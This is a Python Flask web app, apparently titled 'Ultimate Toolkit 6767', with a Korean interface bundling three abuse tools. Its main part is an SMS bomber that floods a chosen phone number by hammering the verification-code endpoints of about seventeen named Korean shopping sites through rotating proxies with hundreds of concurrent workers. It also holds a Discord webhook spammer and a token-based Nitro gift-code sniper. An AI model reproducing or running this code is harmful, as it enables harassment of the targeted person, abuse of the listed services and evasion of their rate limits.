from flask import Flask, request, jsonify, render_template_string
import asyncio
import aiohttp
import random
import re
import os
import threading
from urllib.parse import urlencode

app = Flask(__name__)

STATE = {
    "sms_running": False, "sent": 0, "fail": 0, "logs": [], "log_cursor": 0,
    "nitro_running": False, "nitro_logs": [], "nitro_cursor": 0,
    "_loop": None,
}
LOCK = threading.Lock()

HTML = """
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Ultimate Toolkit 6767</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:monospace;color:#f5e6ea;background:#050203;padding:6px;min-height:100vh}
.app{display:flex;flex-direction:column;background:#0a0406;border:2px solid #ff1f3d;border-radius:10px;overflow:hidden}
.header{padding:11px 18px;background:#160a0e;border-bottom:1px solid #2a0a12;display:flex;justify-content:space-between;align-items:center}
.brand h1{font-size:13px;font-weight:700}
.brand span{font-size:10.5px;color:#a86b78}
.pill{display:flex;align-items:center;gap:6px;padding:5px 11px;border-radius:999px;background:#160a0e;border:1px solid #3d0f1a;font-size:10.5px;color:#a86b78}
.dot{width:6px;height:6px;border-radius:50%;background:#6b3540}
.dot.live{background:#ff1f3d;box-shadow:0 0 10px #ff1f3d;animation:pulse 1.3s infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.5}}
.tabs{display:flex;background:#160a0e;border-bottom:1px solid #2a0a12}
.tab{flex:1;text-align:center;padding:12px;cursor:pointer;font-size:12px;font-weight:700;color:#6b3540;transition:.2s}
.tab.active{color:#ff1f3d;border-bottom:2px solid #ff1f3d}
.main{display:grid;grid-template-columns:1fr;padding:14px;gap:13px;overflow:hidden}
@media(min-width:700px){.main{grid-template-columns:330px 1fr}}
.sidebar{display:flex;flex-direction:column;gap:13px}
.section-title{font-size:10px;font-weight:700;color:#ff1f3d;margin-bottom:7px;text-transform:uppercase}
label.field{display:block;margin-bottom:9px}
label.field>span{display:block;font-size:10px;color:#a86b78;margin-bottom:5px}
input,textarea{width:100%;background:#160a0e;border:1px solid #2a0a12;color:#f5e6ea;padding:8px 11px;border-radius:6px;font-size:13px;font-family:monospace;outline:none}
input:focus,textarea:focus{border-color:#e11d48;box-shadow:0 0 0 3px rgba(225,29,72,.15)}
textarea{height:95px;resize:vertical;font-size:11px;line-height:1.5}
.grid-2{display:grid;grid-template-columns:1fr 1fr;gap:9px}
.stats{display:grid;grid-template-columns:1fr 1fr 1fr;gap:7px}
.stat{background:#160a0e;border:1px solid #2a0a12;border-radius:8px;padding:9px;text-align:center}
.stat .num{font-size:18px;font-weight:700}
.stat .lbl{font-size:9px;color:#6b3540;text-transform:uppercase}
.stat.ok{color:#22c55e}.stat.err{color:#ff1f3d}.stat.tot{color:#fb7185}
.btns{display:grid;grid-template-columns:1fr 1fr;gap:7px}
button{border:none;border-radius:7px;padding:11px;font-size:13px;font-weight:700;font-family:monospace;cursor:pointer;transition:.15s}
button:active{transform:scale(.97)}
button:disabled{opacity:.35;cursor:not-allowed}
.btn-start{background:linear-gradient(135deg,#b91c1c,#ff1f3d);color:#fff}
.btn-start:hover:not(:disabled){box-shadow:0 4px 20px rgba(255,31,61,.6)}
.btn-stop{background:#160a0e;color:#f5e6ea;border:1px solid #3d0f1a}
.btn-stop:hover:not(:disabled){background:#1c070b;border-color:#ff1f3d;color:#ff1f3d}
.content{display:flex;flex-direction:column;overflow:hidden;min-height:300px}
.log-bar{padding:8px 16px;border-bottom:1px solid #2a0a12;display:flex;justify-content:space-between;align-items:center;background:#0a0406}
.log-bar span{font-size:10px;font-weight:700;color:#ff1f3d;text-transform:uppercase}
.log-bar button{background:none;border:none;color:#6b3540;font-size:11px;padding:4px 8px;cursor:pointer}
.log-bar button:hover{color:#a86b78}
.log{flex:1;overflow-y:auto;padding:12px 16px;font-size:11.5px;line-height:1.7;color:#a86b78;background:#050203;max-height:500px}
.log .ok{color:#22c55e;text-shadow:0 0 8px rgba(34,197,94,.4)}
.log .err{color:#ff1f3d;text-shadow:0 0 8px rgba(255,31,61,.5)}
.log .info{color:#94a3b8}
.hidden{display:none!important}
</style>
</head>
<body>
<div class="app">
<div class="header">
<div class="brand"><h1>Ultimate Toolkit</h1><span>6767 all-in-one</span></div>
<div class="pill"><div class="dot" id="dot"></div><span id="state-text">대기중</span></div>
</div>
<div class="tabs">
<div class="tab active" onclick="switchTab('sms', event)">SMS 24/7</div>
<div class="tab" onclick="switchTab('webhook', event)">Webhook</div>
<div class="tab" onclick="switchTab('nitro', event)">Nitro</div>
</div>

<div id="tab-sms" class="main">
<div class="sidebar">
<div>
<div class="section-title">Target</div>
<label class="field"><span>전화번호</span><input type="text" id="sms_target" placeholder="01012345678"></label>
<div class="grid-2">
<label class="field"><span>딜레이(ms)</span><input type="number" id="sms_delay" value="50" min="0"></label>
<label class="field"><span>스레드</span><input type="number" id="sms_threads" value="150" min="1" max="500"></label>
</div>
</div>
<div>
<div class="section-title">Proxies</div>
<label class="field"><span>user:pass@ip:port</span><textarea id="sms_proxies" placeholder="한 줄에 하나씩"></textarea></label>
</div>
<div>
<div class="section-title">제외할 사이트</div>
<label class="field"><span>쉼표로 구분</span><input type="text" id="sms_skip" placeholder="frip, fruitsfamily, goobneshop" value="frip, fruitsfamily, goobneshop"></label>
</div>
<div class="stats">
<div class="stat ok"><div class="num" id="sms_sent">0</div><div class="lbl">성공</div></div>
<div class="stat err"><div class="num" id="sms_fail">0</div><div class="lbl">실패</div></div>
<div class="stat tot"><div class="num" id="sms_total">0</div><div class="lbl">합계</div></div>
</div>
<div class="btns">
<button class="btn-start" id="btn-sms-start" onclick="startSMS()">24시간 시작</button>
<button class="btn-stop" id="btn-sms-stop" onclick="stopSMS()" disabled>중지</button>
</div>
</div>
<div class="content">
<div class="log-bar"><span>SMS Log</span><button onclick="clearLog('sms')">지우기</button></div>
<div class="log" id="log-sms">대기 중...</div>
</div>
</div>

<div id="tab-webhook" class="main hidden">
<div class="sidebar">
<div>
<div class="section-title">Webhook Spammer</div>
<label class="field"><span>Webhook URL</span><input type="text" id="wh_url" placeholder="https://discord.com/api/webhooks/..."></label>
<label class="field"><span>메시지</span><input type="text" id="wh_msg" value="6767 오일업"></label>
<label class="field"><span>횟수</span><input type="number" id="wh_count" value="10"></label>
</div>
<div class="btns"><button class="btn-start" id="btn-wh-start" onclick="startWH()">스팸 시작</button></div>
</div>
<div class="content">
<div class="log-bar"><span>Webhook Log</span><button onclick="clearLog('wh')">지우기</button></div>
<div class="log" id="log-wh">대기 중...</div>
</div>
</div>

<div id="tab-nitro" class="main hidden">
<div class="sidebar">
<div>
<div class="section-title">Nitro Sniper</div>
<label class="field"><span>Token</span><input type="text" id="nitro_token" placeholder="MTE..."></label>
<label class="field"><span>채널 ID</span><input type="text" id="nitro_channel" placeholder="1234567890"></label>
</div>
<div class="btns">
<button class="btn-start" id="btn-nitro-start" onclick="startNitro()">켜기</button>
<button class="btn-stop" id="btn-nitro-stop" onclick="stopNitro()" disabled>끄기</button>
</div>
</div>
<div class="content">
<div class="log-bar"><span>Nitro Log</span><button onclick="clearLog('nitro')">지우기</button></div>
<div class="log" id="log-nitro">대기 중...</div>
</div>
</div>
</div>

<script>
let smsPoll=null, nitroPoll=null;
function switchTab(id, ev){
  if(ev){document.querySelectorAll('.tab').forEach(t=>t.classList.remove('active'));ev.target.classList.add('active');}
  document.querySelectorAll('.main').forEach(m=>m.classList.add('hidden'));
  document.getElementById('tab-'+id).classList.remove('hidden');
}
function appendLog(box, msg){
  const el=document.getElementById('log-'+box);
  const line=document.createElement('div');
  if(msg.startsWith('[+]'))line.className='ok';
  else if(msg.startsWith('[-]'))line.className='err';
  else line.className='info';
  line.textContent=msg;
  el.appendChild(line);
  el.scrollTop=el.scrollHeight;
}
function clearLog(box){document.getElementById('log-'+box).innerHTML='';}

async function startSMS(){
  const data={
    phone:document.getElementById('sms_target').value,
    proxies:document.getElementById('sms_proxies').value,
    skip:document.getElementById('sms_skip').value,
    threads:document.getElementById('sms_threads').value,
    delay:document.getElementById('sms_delay').value
  };
  document.getElementById('log-sms').innerHTML='';
  appendLog('sms','[*] 시작...');
  const res=await fetch('/api/sms/start',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});
  if(res.ok){
    document.getElementById('btn-sms-start').disabled=true;
    document.getElementById('btn-sms-stop').disabled=false;
    document.getElementById('dot').classList.add('live');
    if(smsPoll)clearInterval(smsPoll);
    smsPoll=setInterval(pollSMS,1500);
  }else{
    const j=await res.json().catch(()=>({error:'unknown'}));
    appendLog('sms','[-] 실패: '+j.error);
  }
}
async function pollSMS(){
  try{
    const res=await fetch('/api/sms/status');
    const d=await res.json();
    document.getElementById('sms_sent').textContent=d.sent;
    document.getElementById('sms_fail').textContent=d.fail;
    document.getElementById('sms_total').textContent=d.sent+d.fail;
    (d.logs||[]).forEach(m=>appendLog('sms',m));
    if(!d.running){
      document.getElementById('btn-sms-start').disabled=false;
      document.getElementById('btn-sms-stop').disabled=true;
      document.getElementById('dot').classList.remove('live');
      clearInterval(smsPoll);
    }
  }catch(e){}
}
async function stopSMS(){
  await fetch('/api/sms/stop',{method:'POST'});
  appendLog('sms','[*] 중지 요청');
}
async function startWH(){
  const data={
    url:document.getElementById('wh_url').value,
    msg:document.getElementById('wh_msg').value,
    count:document.getElementById('wh_count').value
  };
  document.getElementById('log-wh').innerHTML='';
  appendLog('wh','[*] 시작...');
  const res=await fetch('/api/webhook',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});
  const j=await res.json().catch(()=>({logs:['error']}));
  if(j.logs)j.logs.forEach(m=>appendLog('wh',m));
  else appendLog('wh','[-] '+j.error);
}
async function startNitro(){
  const data={
    token:document.getElementById('nitro_token').value,
    channel:document.getElementById('nitro_channel').value
  };
  document.getElementById('log-nitro').innerHTML='';
  appendLog('nitro','[*] 가동...');
  const res=await fetch('/api/nitro/start',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});
  if(res.ok){
    document.getElementById('btn-nitro-start').disabled=true;
    document.getElementById('btn-nitro-stop').disabled=false;
    if(nitroPoll)clearInterval(nitroPoll);
    nitroPoll=setInterval(pollNitro,2000);
  }else{
    const j=await res.json().catch(()=>({error:'unknown'}));
    appendLog('nitro','[-] 실패: '+j.error);
  }
}
async function pollNitro(){
  try{
    const res=await fetch('/api/nitro/status');
    const d=await res.json();
    (d.logs||[]).forEach(m=>appendLog('nitro',m));
    if(!d.running){
      document.getElementById('btn-nitro-start').disabled=false;
      document.getElementById('btn-nitro-stop').disabled=true;
      clearInterval(nitroPoll);
    }
  }catch(e){}
}
async function stopNitro(){
  await fetch('/api/nitro/stop',{method:'POST'});
  appendLog('nitro','[*] 중지 요청');
}
</script>
</body>
</html>
"""


def push_sms(msg):
    with LOCK:
        STATE["logs"].append(msg)
        if len(STATE["logs"]) > 200:
            trim = len(STATE["logs"]) - 200
            STATE["logs"] = STATE["logs"][-200:]
            STATE["log_cursor"] = max(0, STATE["log_cursor"] - trim)


def push_nitro(msg):
    with LOCK:
        STATE["nitro_logs"].append(msg)
        if len(STATE["nitro_logs"]) > 200:
            trim = len(STATE["nitro_logs"]) - 200
            STATE["nitro_logs"] = STATE["nitro_logs"][-200:]
            STATE["nitro_cursor"] = max(0, STATE["nitro_cursor"] - trim)


def split_phone(phone):
    clean = re.sub(r"[^0-9]", "", phone or "")
    if len(clean) == 11:
        p1, p2, p3 = clean[:3], clean[3:7], clean[7:]
    elif len(clean) == 10:
        p1, p2, p3 = clean[:3], clean[3:6], clean[6:]
    else:
        raise ValueError("10~11자리 숫자만")
    return {"plain": clean, "dashed": f"{p1}-{p2}-{p3}", "p1": p1, "p2": p2, "p3": p3}


ENDPOINTS = [
    {"name": "shopma", "url": "https://www.shopma.net/memjoin/epwsend.asp", "method": "POST", "type": "form", "payload": lambda p: {"phone": p["dashed"], "gub": "pe", "mobEm": "0", "cjumin1": "2011-01-01", "cname": ""}, "success": lambda r, t: r == 200},
    {"name": "idus", "url": "https://www.idus.com/v2/api/aggregator/v1/user/cellphone/authentication", "method": "POST", "type": "json", "payload": lambda p: {"cellphone": p["dashed"], "from_seller": "0", "only_auth": "1", "platform": "web"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.idus.com", "Referer": "https://www.idus.com/"}},
    {"name": "wivismall", "url": "https://www.wivismall.com/customer/certno/send", "method": "POST", "type": "json", "payload": lambda p: {"cellPhnno": p["dashed"], "certnoSendGb": "JOIN", "certType": "MOBILE"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wivismall.com", "Referer": "https://www.wivismall.com/"}},
    {"name": "uglyus", "url": "https://api.uglyus.co.kr/users/send-validation", "method": "POST", "type": "json", "payload": lambda p: {"phone": p["plain"]}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://uglyus.co.kr", "Referer": "https://uglyus.co.kr/"}},
    {"name": "boribori", "url": "https://apix.boribori.co.kr/member/auth/nonMem", "method": "POST", "type": "json", "payload": lambda p: {"phone": p["dashed"], "siteCd": "2", "countryCd": "001", "langCd": "001", "deviceCd": "001", "mandM": "b_bori_pc_seo"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.boribori.co.kr", "Referer": "https://www.boribori.co.kr/"}},
    {"name": "frip", "url": "https://identity.frip.co.kr/validation/phone/request", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p["plain"]}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://www.frip.co.kr", "Referer": "https://www.frip.co.kr/"}},
    {"name": "mimi", "url": "https://www.miminemarket.com/Mypage/SendSmsTokenNum", "method": "POST", "type": "json", "payload": lambda p: {"sc_type": "6", "sc_htel1": p["p1"], "sc_htel2": p["p2"], "sc_htel3": p["p3"]}, "success": lambda r, t: r == 200 and '"result":"ok"' in t},
    {"name": "8dogam", "url": "https://api.8dogam.com/web/verifications/sms", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p["plain"]}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.8dogam.com", "Referer": "https://www.8dogam.com/"}},
    {"name": "noble", "url": "https://www.nnoble.co.kr/html/_include/send_sms.php", "method": "POST", "type": "form", "payload": lambda p: {"phone": p["dashed"], "type": "join"}, "success": lambda r, t: r == 200},
    {"name": "giftishow", "url": lambda p: f"https://mobilecs.giftishow.co.kr/user/sendAuthNum?user_tel_num={p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200, "headers": {"Referer": "https://www.giftishow.co.kr/", "Origin": "https://www.giftishow.co.kr"}},
    {"name": "wingeat", "url": "https://api.wingeat.com/api/auth/sms/send", "method": "POST", "type": "json", "payload": lambda p: {"phone": p["plain"]}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wingeat.com", "Referer": "https://www.wingeat.com/"}},
    {"name": "oasis", "url": lambda p: f"https://www.oasis.co.kr/join/sendOtp/{p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200},
    {"name": "motnany", "url": "https://asia-northeast3-motnanymarket.cloudfunctions.net/motnanyApi/auth/phone", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p["plain"]}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.motnany.com", "Referer": "https://www.motnany.com/"}},
    {"name": "fruitsfamily", "url": "https://web-server.production.fruitsfamily.com/graphql", "method": "POST", "type": "json", "payload": lambda p: {"operationName": "requestIdentificationV2", "query": "query requestIdentificationV2($phone: String!) {\n requestIdentificationV2(phone: $phone)\n}", "variables": {"phone": p["plain"]}}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.fruitsfamily.com", "Referer": "https://www.fruitsfamily.com/"}},
    {"name": "lookpin", "url": "https://api.lookpin.co.kr/api/v3/sms-auth", "method": "POST", "type": "json", "payload": lambda p: {"phone_number": p["plain"], "app_hash": None, "country_code": None}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.lookpin.co.kr", "Referer": "https://www.lookpin.co.kr/", "lookpin-app-version": "2.18.18", "lookpin-platform": "Web-Renewal"}},
    {"name": "goobneshop", "url": "https://api.goobneshop.co.kr/api/public/phone/auth/member/send", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p["plain"]}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.goobneshop.co.kr", "Referer": "https://www.goobneshop.co.kr/"}},
    {"name": "kurly", "url": "https://api.kurly.com/member/proxy/member-main/v1/member/sign-up/send/auth-code", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p["plain"]}, "success": lambda r, t: r in (200, 204), "headers": {"Origin": "https://www.kurly.com"}},
]


def _get_loop():
    with LOCK:
        loop = STATE.get("_loop")
        if loop is None or loop.is_closed():
            loop = asyncio.new_event_loop()
            STATE["_loop"] = loop
            t = threading.Thread(target=_run_loop, args=(loop,), daemon=True)
            t.start()
        return loop


def _run_loop(loop):
    asyncio.set_event_loop(loop)
    try:
        loop.run_forever()
    except Exception:
        pass


async def _sms_worker(phone, proxies, active_endpoints, threads, delay_ms):
    p = split_phone(phone)
    delay = delay_ms / 1000.0
    sem = asyncio.Semaphore(threads)
    connector = aiohttp.TCPConnector(limit=threads * 2, ssl=False, force_close=False)
    timeout = aiohttp.ClientTimeout(total=4, connect=3)
    try:
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            async def send_one():
                if not STATE["sms_running"]:
                    return
                async with sem:
                    if not STATE["sms_running"]:
                        return
                    proxy_raw = random.choice(proxies)
                    proxy = proxy_raw if "://" in proxy_raw else f"http://{proxy_raw}"
                    ep = random.choice(active_endpoints)
                    try:
                        headers = {"User-Agent": "Mozilla/5.0", "Accept": "application/json, text/plain, */*"}
                        headers.update(ep.get("headers") or {})
                        url = ep["url"](p) if callable(ep["url"]) else ep["url"]
                        payload = ep["payload"](p)
                        req_type = ep.get("type", "json")
                        kwargs = {}
                        if ep["method"] == "GET":
                            if req_type in ("json", "form"):
                                kwargs["params"] = payload
                        else:
                            if req_type == "json":
                                kwargs["json"] = payload
                                headers["Content-Type"] = "application/json"
                            elif req_type == "form":
                                kwargs["data"] = urlencode(payload)
                                headers["Content-Type"] = "application/x-www-form-urlencoded"
                        if ep["method"] == "GET":
                            async with session.get(url, headers=headers, proxy=proxy, **kwargs) as r:
                                status, text = r.status, (await r.read()).decode("utf-8", "ignore")
                        else:
                            async with session.post(url, headers=headers, proxy=proxy, **kwargs) as r:
                                status, text = r.status, (await r.read()).decode("utf-8", "ignore")
                        if ep["success"](status, text):
                            with LOCK:
                                STATE["sent"] += 1
                            push_sms(f"[+] {ep['name']} {status}")
                        else:
                            with LOCK:
                                STATE["fail"] += 1
                            if status in (403, 429):
                                push_sms(f"[-] {ep['name']} 밴 {status}")
                    except asyncio.CancelledError:
                        raise
                    except Exception:
                        with LOCK:
                            STATE["fail"] += 1
                    finally:
                        if delay > 0:
                            try:
                                await asyncio.sleep(delay)
                            except asyncio.CancelledError:
                                pass
            pending = set()
            while STATE["sms_running"]:
                pending = {t for t in pending if not t.done()}
                while len(pending) < threads and STATE["sms_running"]:
                    pending.add(asyncio.create_task(send_one()))
                await asyncio.sleep(0.01)
            for t in pending:
                t.cancel()
            if pending:
                await asyncio.gather(*pending, return_exceptions=True)
    finally:
        STATE["sms_running"] = False


async def _nitro_worker(token, channel):
    headers = {"Authorization": token, "User-Agent": "Mozilla/5.0"}
    url = f"https://discord.com/api/v9/channels/{channel}/messages?limit=20"
    seen = set()
    try:
        async with aiohttp.ClientSession() as session:
            while STATE["nitro_running"]:
                try:
                    async with session.get(url, headers=headers, timeout=8) as r:
                        if r.status == 200:
                            for m in await r.json():
                                if m["id"] in seen:
                                    continue
                                seen.add(m["id"])
                                match = re.search(r"(?:discord\.gift/|discord\.com/gifts/|discordapp\.com/gifts/)([A-Za-z0-9_-]{16,24})", m.get("content") or "")
                                if not match:
                                    continue
                                code = match.group(1)
                                push_nitro(f"[!] {code}")
                                claim = f"https://discord.com/api/v9/entitlements/gift-codes/{code}/redeem"
                                async with session.post(claim, headers=headers, json={}) as cr:
                                    if cr.status == 200:
                                        push_nitro(f"[+] CLAIMED {code}")
                                    else:
                                        push_nitro(f"[-] fail {code} {cr.status}")
                        elif r.status in (401, 403):
                            push_nitro(f"[-] 토큰 무효 {r.status}")
                            break
                except asyncio.CancelledError:
                    raise
                except Exception:
                    pass
                try:
                    await asyncio.sleep(2)
                except asyncio.CancelledError:
                    break
    finally:
        STATE["nitro_running"] = False


@app.route("/")
def index():
    return render_template_string(HTML)


@app.route("/api/health")
def health():
    return jsonify({"ok": True, "sms": STATE["sms_running"], "nitro": STATE["nitro_running"]})


@app.route("/api/sms/start", methods=["POST"])
def sms_start():
    if STATE["sms_running"]:
        return jsonify({"error": "이미 실행중"}), 400
    data = request.get_json(silent=True) or {}
    proxies = [p.strip() for p in (data.get("proxies") or "").splitlines() if p.strip()]
    if not proxies:
        return jsonify({"error": "프록시 없음"}), 400
    skip_raw = (data.get("skip") or "").strip()
    skip = {s.strip().lower() for s in re.split(r"[,，\s]+", skip_raw) if s.strip()}
    active = [e for e in ENDPOINTS if e["name"].lower() not in skip]
    if not active:
        return jsonify({"error": "제외 후 엔드포인트 0개"}), 400
    try:
        phone = (data.get("phone") or "").strip()
        split_phone(phone)
        threads = max(1, min(int(data.get("threads", 150)), 500))
        delay_ms = max(0, int(data.get("delay", 50)))
    except (ValueError, TypeError) as e:
        return jsonify({"error": str(e)}), 400
    with LOCK:
        STATE["sms_running"] = True
        STATE["sent"] = 0
        STATE["fail"] = 0
        STATE["logs"] = []
        STATE["log_cursor"] = 0
    push_sms(f"[*] 시작 — 활성 {len(active)}개 / 제외 {len(skip)}개")
    loop = _get_loop()
    asyncio.run_coroutine_threadsafe(_sms_worker(phone, proxies, active, threads, delay_ms), loop)
    return jsonify({"status": "started"})


@app.route("/api/sms/stop", methods=["POST"])
def sms_stop():
    STATE["sms_running"] = False
    push_sms("[*] 중지")
    return jsonify({"status": "stopped"})


@app.route("/api/sms/status")
def sms_status():
    with LOCK:
        cur = STATE["log_cursor"]
        new = STATE["logs"][cur:]
        STATE["log_cursor"] = len(STATE["logs"])
        return jsonify({"running": STATE["sms_running"], "sent": STATE["sent"], "fail": STATE["fail"], "logs": new})


@app.route("/api/webhook", methods=["POST"])
def webhook_route():
    data = request.get_json(silent=True) or {}
    url = data.get("url") or ""
    msg = (data.get("msg") or "6767")[:2000]
    try:
        count = max(1, min(int(data.get("count", 10)), 500))
    except (ValueError, TypeError):
        return jsonify({"error": "count 숫자여야"}), 400
    if not url.startswith("https://discord.com/api/webhooks/"):
        return jsonify({"error": "URL 형식 틀림"}), 400
    logs = []

    async def run():
        async with aiohttp.ClientSession() as session:
            for i in range(count):
                try:
                    async with session.post(url, json={"content": msg}, timeout=5) as r:
                        if r.status in (200, 204):
                            logs.append(f"[+] {i+1}/{count}")
                        elif r.status == 429:
                            try:
                                wait = float((await r.json()).get("retry_after", 1.0))
                            except Exception:
                                wait = 1.0
                            logs.append(f"[!] 레이트리밋 {wait}초")
                            await asyncio.sleep(wait)
                        else:
                            logs.append(f"[-] {i+1} 실패 {r.status}")
                except Exception as e:
                    logs.append(f"[-] {i+1} 에러 {type(e).__name__}")
                await asyncio.sleep(0.1)

    asyncio.run(run())
    return jsonify({"logs": logs})


@app.route("/api/nitro/start", methods=["POST"])
def nitro_start():
    if STATE["nitro_running"]:
        return jsonify({"error": "이미 실행중"}), 400
    data = request.get_json(silent=True) or {}
    token = (data.get("token") or "").strip()
    if token.lower().startswith("bearer "):
        token = token[7:].strip()
    channel = (data.get("channel") or "").strip()
    if not token or len(token) < 20:
        return jsonify({"error": "토큰 필요"}), 400
    if not channel.isdigit():
        return jsonify({"error": "채널ID 숫자여야"}), 400
    with LOCK:
        STATE["nitro_running"] = True
        STATE["nitro_logs"] = []
        STATE["nitro_cursor"] = 0
    push_nitro("[*] 가동")
    loop = _get_loop()
    asyncio.run_coroutine_threadsafe(_nitro_worker(token, channel), loop)
    return jsonify({"status": "started"})


@app.route("/api/nitro/stop", methods=["POST"])
def nitro_stop():
    STATE["nitro_running"] = False
    push_nitro("[*] 중지")
    return jsonify({"status": "stopped"})


@app.route("/api/nitro/status")
def nitro_status():
    with LOCK:
        cur = STATE["nitro_cursor"]
        new = STATE["nitro_logs"][cur:]
        STATE["nitro_cursor"] = len(STATE["nitro_logs"])
        return jsonify({"running": STATE["nitro_running"], "logs": new})


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, threaded=True)
